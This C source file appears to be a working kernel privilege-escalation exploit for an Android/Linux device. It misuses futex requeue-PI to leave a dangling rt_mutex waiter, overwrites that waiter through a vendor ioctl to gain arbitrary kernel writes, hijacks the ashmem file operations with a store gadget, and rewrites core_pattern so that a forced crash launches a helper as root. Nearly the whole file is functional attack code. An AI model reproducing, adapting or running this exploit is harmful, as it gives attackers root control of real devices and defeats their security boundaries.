#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "glstage.h"

#define EREC_WRITE_EVENT 0xad01
#define GL_FUTEX_TIMEOUT_MS 400
#define SCHED_BATCH_ID 3

/* One set of futex words PER CALL.
 *
 * gl_write() cannot reap its threads: the waiter has to keep spinning in user
 * space so nothing else is ever pushed on its kernel stack, and the owner is
 * parked inside FUTEX_LOCK_PI.  Reusing one pair of futex words therefore makes
 * the second call collide with the first call's still-live threads -- measured
 * on gl-cred-r24, where write 1 succeeded and write 2's CMP_REQUEUE_PI returned
 * 1 (Success) instead of -EDEADLK.  A fresh slot per call keeps them apart. */
#define GL_SLOTS 8
static uint32_t g_inner[GL_SLOTS], g_park[GL_SLOTS], g_target[GL_SLOTS];
static int g_slot_next;
static volatile int g_w_tid, g_w_ready, g_o_started, g_carrier_done;
static int g_hwfd = -1;
static int g_verbose;
static uint8_t g_carrier[GL_CARRIER_LEN];

static void put64(void *p, uint64_t v) { memcpy(p, &v, 8); }
static void put32(void *p, uint32_t v) { memcpy(p, &v, 4); }

static long fx(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2,
	       uint32_t v3)
{
	return syscall(SYS_futex, u, op, v, t, u2, v3);
}

/* ---- the three participants ------------------------------------------- */

static void *gl_waiter(void *arg)
{
	int k = (int)(long)arg;
	prctl(PR_SET_NAME, "glwait", 0, 0, 0);
	g_w_tid = (int)syscall(SYS_gettid);
	g_inner[k] = 0;
	long r = fx(&g_inner[k], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	if (g_verbose)
		printf("[gl] W LOCK_PI(inner)=%ld e=%d\n", r, errno);
	__atomic_store_n(&g_w_ready, 1, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&g_o_started, __ATOMIC_ACQUIRE))
		;

	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	ts.tv_nsec += (long)GL_FUTEX_TIMEOUT_MS * 1000000L;
	if (ts.tv_nsec >= 1000000000L) {
		ts.tv_sec++;
		ts.tv_nsec -= 1000000000L;
	}
	r = fx(&g_park[k], FUTEX_WAIT_REQUEUE_PI, 0, &ts, &g_target[k], 0);
	if (g_verbose)
		printf("[gl] W WAIT_REQUEUE_PI=%ld e=%d\n", r, errno);

	/* The stale pi_blocked_on now exists.  This ioctl is the last syscall
	 * this thread ever makes: its 1288-byte copy rewrites the dangling
	 * waiter, and any further syscall would push a frame at the same depth
	 * and wipe it. */
	ioctl(g_hwfd, EREC_WRITE_EVENT, g_carrier);
	__atomic_store_n(&g_carrier_done, 1, __ATOMIC_RELEASE);
	for (;;)
		__asm__ __volatile__("yield" ::: "memory");
	return NULL;
}

static void *gl_owner(void *arg)
{
	int k = (int)(long)arg;
	prctl(PR_SET_NAME, "glown", 0, 0, 0);
	g_target[k] = 0;
	long r = fx(&g_target[k], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	if (g_verbose)
		printf("[gl] O LOCK_PI(target)=%ld e=%d\n", r, errno);
	__atomic_store_n(&g_o_started, 1, __ATOMIC_RELEASE);
	usleep(30000);
	r = fx(&g_inner[k], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	if (g_verbose)
		printf("[gl] O LOCK_PI(inner)=%ld e=%d (blocks)\n", r, errno);
	for (;;)
		pause();
	return NULL;
}

static long sched_nice(int tid, int nice)
{
	struct {
		uint32_t size, sched_policy;
		uint64_t sched_flags;
		int32_t sched_nice;
		uint32_t sched_priority;
		uint64_t runtime, deadline, period;
	} attr;
	memset(&attr, 0, sizeof(attr));
	attr.size = sizeof(attr);
	attr.sched_policy = SCHED_BATCH_ID;
	attr.sched_nice = nice;
	return syscall(SYS_sched_setattr, tid, &attr, 0);
}

/* ---- page layout ------------------------------------------------------- */

void gl_build_page(uint8_t *p, size_t len, uint64_t S, uint64_t store_gadget,
		   uint64_t fake_task, struct gl_page *out)
{
	memset(p, 0, len);

	out->base = S + GL_HDR;
	out->lock = out->base + GL_LOCK_OFF;
	out->waiter = out->base + GL_W_OFF;
	out->fops = out->base + GL_FOPS_OFF;
	out->task = fake_task;

	/* Keep a recognisable word for host-side inspection. */
	put64(p, 0x4d4d5245434c3031ull);

	uint8_t *lk = p + GL_LOCK_OFF;
	put32(lk + 0x00, 0);		  /* wait_lock, unlocked */
	put64(lk + 0x08, 0);		  /* waiters.rb_root.rb_node */
	put64(lk + 0x10, out->waiter);	  /* waiters.rb_leftmost */
	put64(lk + 0x18, 0);		  /* owner = NULL -> chain ends here */

	uint8_t *w = p + GL_W_OFF;
	memset(w, 0, 0x60);
	put64(w + 0x38, out->lock);	  /* satisfies BUG_ON(w->lock != lock) */

	/* Three independent lock/waiter pairs for up to three writes. */
	for (int i = 0; i < GL_PAIR_COUNT; i++) {
		size_t off = GL_PAIR_BASE + (size_t)i * GL_PAIR_STRIDE;
		uint8_t *plk = p + off;
		uint8_t *pw = p + off + 0x80;
		out->locks[i] = out->base + off;
		out->waiters[i] = out->base + off + 0x80;
		put32(plk + 0x00, 0);
		put64(plk + 0x08, 0);
		put64(plk + 0x10, out->waiters[i]);
		put64(plk + 0x18, 0);
		memset(pw, 0, 0x60);
		put64(pw + 0x38, out->locks[i]);
	}

#ifdef GL_SCHED_CAPTURE
	/* ---- capture experiment: make the walk take the owner branch [10]/[11]
	 * and read back the static sched_class pointer the kernel writes.
	 * owner(FT) at page offset 0x1400; donor (g_gl_page.task = S+0x1000) at 0x1000. */
	{
		uint64_t FT = S + 0x1400, PRV = S + 0x1800;
		uint8_t *t = p + 0x1400;
		uint8_t *d = p + 0x1000;
		uint8_t *plk = p + GL_PAIR_BASE;
		uint8_t *pw = p + GL_PAIR_BASE + 0x80;

		put32(d + 0x28, 0x100);   /* donor usage */
		put32(d + 0x140, 30);     /* donor prio (rt range) */
		put32(d + 0x148, 120);
		put32(t + 0x28, 0x100);   /* FT usage */
		put32(t + 0x118, 0);      /* on_cpu */
		put32(t + 0x11c, 0);      /* cpu = 0 */
		put32(t + 0x13c, 0);      /* on_rq = 0 */
		put32(t + 0x140, 0);      /* prio (must differ from captured 30) */
		put32(t + 0x148, 50);     /* normal_prio */
		put64(t + 0x150, PRV);    /* sched_class -> zeroed area (prev class) */
		put64(plk + 0x18, FT);    /* lock->owner = fake task: walk enters [10] */
		put32(pw + 0x50, 200);    /* page waiter prio > stale waiter's prio
					   * so the re-enqueued stale waiter is leftmost */
	}
#endif

	uint8_t *f = p + GL_FOPS_OFF;
	memset(f, 0, 0x100);
	put64(f + 0x00, 0);		  /* owner: fops_get(NULL) is fine */
	put64(f + 0x48, store_gadget);	  /* unlocked_ioctl */
}

/* ---- the write -------------------------------------------------------- */

int gl_write(uint64_t fake_lock, uint64_t fake_task, uint64_t target,
	     uint64_t value, int hwlog_fd, int verbose)
{
	g_verbose = verbose;
	g_hwfd = hwlog_fd;
	int slot = g_slot_next++ % GL_SLOTS;
	g_inner[slot] = g_park[slot] = g_target[slot] = 0;
	g_w_ready = g_o_started = g_carrier_done = 0;
	g_w_tid = 0;

	memset(g_carrier, 0, sizeof(g_carrier));
	uint8_t *w = g_carrier + GL_WAITER_OFF;
	put64(w + 0x00, value);	 /* __rb_parent_color: the value that gets stored */
	put64(w + 0x08, 0);	 /* rb_right = NULL -> one-child erase path */
	put64(w + 0x10, target); /* rb_left: the address that gets stored to */
	put64(w + 0x18, 0);	 /* pi_tree_entry, unused on the ownerless path */
	put64(w + 0x20, 0);
	put64(w + 0x28, 0);
	put64(w + 0x30, fake_task); /* waiter->task, only fed to wake_up_process */
	put64(w + 0x38, fake_lock); /* waiter->lock */
	put32(w + 0x40, 0);	  /* major_prio */
	put32(w + 0x44, 0);	  /* major_only */
	put32(w + 0x48, 3);	  /* qos: keeps waiter_equal() from short-circuiting */
	put32(w + 0x4c, 0);	  /* vip_prio */
	put32(w + 0x50, 0);	  /* prio (0 is RT, so the generic rule applies
				   * and 0 != task->prio still reports "different") */
	put32(w + 0x54, 0);
	put64(w + 0x58, 0);	  /* deadline */

	pthread_t wt, ot;
	if (pthread_create(&wt, NULL, gl_waiter, (void *)(long)slot) != 0) {
		if (verbose)
			printf("[gl] pthread_create(waiter) failed\n");
		return -1;
	}
	while (!__atomic_load_n(&g_w_ready, __ATOMIC_ACQUIRE))
		usleep(500);
	if (pthread_create(&ot, NULL, gl_owner, (void *)(long)slot) != 0) {
		if (verbose)
			printf("[gl] pthread_create(owner) failed\n");
		return -1;
	}
	while (!__atomic_load_n(&g_o_started, __ATOMIC_ACQUIRE))
		usleep(500);
	usleep(60000);

	errno = 0;
	long r = fx(&g_park[slot], FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
		    &g_target[slot], g_park[slot]);
	int e = errno;
	if (verbose)
		printf("[gl] CMP_REQUEUE_PI=%ld errno=%d (%s)\n", r, e,
		       strerror(e));
	if (r != -1 || e != EDEADLK) {
		if (verbose)
			printf("[gl] expected -EDEADLK, not reached\n");
		return -1;
	}

	for (int i = 0; i < 3000; i++) {
		if (__atomic_load_n(&g_carrier_done, __ATOMIC_ACQUIRE))
			break;
		usleep(1000);
	}
	if (!__atomic_load_n(&g_carrier_done, __ATOMIC_ACQUIRE)) {
		if (verbose)
			printf("[gl] carrier never ran\n");
		return -1;
	}
	if (verbose)
		printf("[gl] carrier landed on tid %d; triggering walk\n",
		       g_w_tid);

	errno = 0;
	long sr = sched_nice(g_w_tid, 19);
	if (verbose)
		printf("[gl] sched_setattr(tid %d, nice 19)=%ld errno=%d\n",
		       g_w_tid, sr, errno);
	return 0;
}

/* ---- escalation ------------------------------------------------------- */

static int write_all(int fd, const void *buf, size_t len)
{
	const char *p = buf;
	while (len) {
		ssize_t n = write(fd, p, len);
		if (n <= 0)
			return -1;
		p += n;
		len -= (size_t)n;
	}
	return 0;
}

static int read_file(const char *path, char *buf, size_t len)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	ssize_t n = read(fd, buf, len - 1);
	close(fd);
	if (n < 0)
		return -1;
	buf[n] = 0;
	return (int)n;
}

/* Runs as uid 0, started by the kernel as the core-dump pipe handler. */
int gl_helper_main(const char *proof)
{
	char status[2048] = {0};
	read_file("/proc/self/status", status, sizeof(status));

	int fd = open(proof, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (fd < 0)
		fd = open("/tmp/rooted", O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (fd >= 0) {
		char line[256];
		int n = snprintf(line, sizeof(line),
				 "MARK_CORE_RAN uid=%d euid=%d\n", (int)getuid(),
				 (int)geteuid());
		write_all(fd, line, (size_t)n);
		const char *caps = strstr(status, "CapEff:");
		if (caps) {
			const char *nl = strchr(caps, '\n');
			if (nl)
				write_all(fd, caps, (size_t)(nl - caps + 1));
		}
		const char *uidl = strstr(status, "Uid:");
		if (uidl) {
			const char *nl = strchr(uidl, '\n');
			if (nl)
				write_all(fd, uidl, (size_t)(nl - uidl + 1));
		}
		close(fd);
	}
	return 0;
}

int gl_escalate(uint64_t core_pattern, uint64_t store_gadget,
		const char *helper_path, int verbose)
{
	(void)store_gadget;

	int fd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
	if (fd < 0)
		fd = open("/dev/ashmem", O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		printf("[gl] open /dev/ashmem: %s\n", strerror(errno));
		return -1;
	}
	if (verbose)
		printf("[gl] /dev/ashmem fd=%d (f_op is ours if the write landed)\n",
		       fd);

	char pat[32];
	int n = snprintf(pat, sizeof(pat), "|%s h", helper_path);
	if (verbose)
		printf("[gl] core_pattern <- '%s' (%d bytes)\n", pat, n);

	/* unlocked_ioctl is now "str x1, [x2]; ret", so ioctl(fd, w, a) stores
	 * the zero-extended w at a.  Four bytes at a time, ascending, so the
	 * zero half of each store is overwritten by the next one. */
	for (int i = 0; i < n; i += 4) {
		uint32_t word = 0;
		int chunk = n - i >= 4 ? 4 : n - i;
		memcpy(&word, pat + i, (size_t)chunk);
		errno = 0;
		long r = ioctl(fd, word, (unsigned long)(core_pattern + i));
		printf("[gl] ioctl(%#x, %#llx) -> %ld errno=%d\n", word,
		       (unsigned long long)(core_pattern + i), r, errno);
	}
	close(fd);

	char now[256] = {0};
	if (read_file("/proc/sys/kernel/core_pattern", now, sizeof(now)) > 0) {
		if (verbose)
			printf("[gl] core_pattern now = '%s'\n", now);
		if (strncmp(now, pat, (size_t)n) != 0) {
			if (verbose)
				printf("[gl] core_pattern was NOT rewritten\n");
			return -1;
		}
	}

	int lim = open("/proc/sys/kernel/core_pipe_limit", O_WRONLY | O_CLOEXEC);
	if (lim >= 0) {
		write_all(lim, "16", 2);
		close(lim);
	}

	unlink("/tmp/rooted");
	pid_t p = fork();
	if (p == 0) {
		/* A real fault in an ordinary process: dumpable matters, because
		 * setuid() clears it and do_coredump() then refuses. */
		prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
		struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
		setrlimit(RLIMIT_CORE, &rl);
		signal(SIGSEGV, SIG_DFL);
		*(volatile int *)0x12345000 = 1;
		_exit(0);
	}
	int st = 0;
	if (p > 0)
		waitpid(p, &st, 0);
	if (verbose)
		printf("[gl] victim status=%d sig=%d\n", st,
		       WIFSIGNALED(st) ? WTERMSIG(st) : -1);

	for (int i = 0; i < 60; i++) {
		if (access("/tmp/rooted", F_OK) == 0)
			break;
		usleep(100000);
	}
	char proof[512] = {0};
	if (read_file("/tmp/rooted", proof, sizeof(proof)) > 0) {
		printf("[gl] RESULT: kernel ran the helper as uid 0\n%s", proof);
		return strstr(proof, "uid=0") ? 0 : -1;
	}
	if (verbose)
		printf("[gl] RESULT: no proof file\n");
	return -1;
}

/* ---- misc ------------------------------------------------------------- */

/* Look one symbol up in a plain "addr type name" file of the same shape as
 * /proc/kallsyms.  This is how the device build gets its five addresses: on the
 * device /proc/kallsyms is denied to uid 2000, so they have to be supplied from
 * outside (a root shell after boot, or <System.map> plus the runtime slide). */
static int gl_ksym_file(const char *path, const char *name, uint64_t *out)
{
	FILE *f = fopen(path, "r");
	char sym[160], type;
	unsigned long long addr;
	int rc = -1;

	if (!f)
		return -1;
	while (fscanf(f, "%llx %c %159s", &addr, &type, sym) == 3) {
		if (strcmp(sym, name) == 0) {
			*out = (uint64_t)addr;
			rc = 0;
			break;
		}
	}
	fclose(f);
	return rc;
}

int gl_ksym(const char *name, uint64_t *out)
{
#ifdef GL_SYMS_FILE_DEFAULT
	if (gl_ksym_file(GL_SYMS_FILE_DEFAULT, name, out) == 0)
		return 0;
#endif
	const char *envf = getenv("GL_SYMS_FILE");
	if (envf && gl_ksym_file(envf, name, out) == 0)
		return 0;
#ifdef GL_NO_KALLSYMS
	(void)name;
	(void)out;
	return -1;
#else
	FILE *f = fopen("/proc/kallsyms", "r");
	if (!f)
		return -1;
	char sym[160];
	char type;
	unsigned long long addr;
	int rc = -1;
	while (fscanf(f, "%llx %c %159s", &addr, &type, sym) == 3) {
		if (strcmp(sym, name) == 0) {
			*out = (uint64_t)addr;
			rc = 0;
			break;
		}
	}
	fclose(f);
	return rc;
#endif
}

int gl_make_ashmem_node(char *path, size_t path_len)
{
	FILE *f = fopen("/proc/misc", "r");
	if (!f)
		return -1;
	int minor, found = -1;
	char name[128];
	while (fscanf(f, "%d %127s", &minor, name) == 2) {
		if (strcmp(name, "ashmem") == 0) {
			found = minor;
			break;
		}
	}
	fclose(f);
	if (found < 0)
		return -1;
	snprintf(path, path_len, "/dev/ashmem");
	unlink(path);
	if (mknod(path, S_IFCHR | 0666, makedev(10, found)) != 0)
		return -1;
	/* mknod() applies the process umask, and the attacker is not the owner,
	 * so force the mode the device node has on a real system. */
	return chmod(path, 0666);
}
